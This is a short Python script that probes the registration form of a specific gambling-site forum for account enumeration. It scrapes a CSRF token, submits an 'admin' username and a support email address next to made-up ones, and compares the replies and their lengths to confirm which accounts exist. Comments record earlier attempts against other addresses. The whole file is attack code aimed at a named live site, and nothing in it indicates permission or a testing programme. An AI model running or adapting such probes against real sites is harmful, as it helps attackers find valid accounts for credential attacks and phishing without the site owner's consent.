import requests
import re
import sys

def test():
    url = "https://forum.1win.com/register/"
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/123.0.0.0",
        "X-Requested-With": "XMLHttpRequest"
    }

    session = requests.Session()
    r = session.get(url, headers=headers)
    csrf = re.search(r'name="csrfKey" value="([a-f0-9]+)"', r.text).group(1)

    print(f"CSRF: {csrf}")

    # Test Username enum
    admin_user = session.post(url, data={'username': 'admin', 'csrfKey': csrf}, headers=headers)
    fake_user = session.post(url, data={'username': 'xzxzxzxz_fake_777', 'csrfKey': csrf}, headers=headers)

    print(f"Admin User Resp Length: {len(admin_user.text)}")
    print(f"Fake User Resp Length: {len(fake_user.text)}")
    if "in use" in admin_user.text.lower():
        print("[+] SUCCESS: Username enumeration finding confirmed via 'in use' string.")
    
    # Test Email enum
    # admin@1win.pro didn't work earlier, maybe it's not registered.
    # Let's try admin@gmail.com or support@1win.xyz
    real_email = "support@1win.pro"
    fake_email = "fake_user_not_real_12345@gmail.com"
    
    admin_email = session.post(url, data={'email_address': real_email, 'csrfKey': csrf}, headers=headers)
    fake_email_resp = session.post(url, data={'email_address': fake_email, 'csrfKey': csrf}, headers=headers)
    
    print(f"Admin Email Resp Length: {len(admin_email.text)}")
    print(f"Fake Email Resp Length: {len(fake_email_resp.text)}")
    
    if "in use" in admin_email.text.lower() or "already" in admin_email.text.lower():
        print("[+] SUCCESS: Email enumeration finding confirmed.")
    elif len(admin_email.text) != len(fake_email_resp.text):
         print(f"[!] Email Responses Differ in Length: {len(admin_email.text)} vs {len(fake_email_resp.text)}")

test()
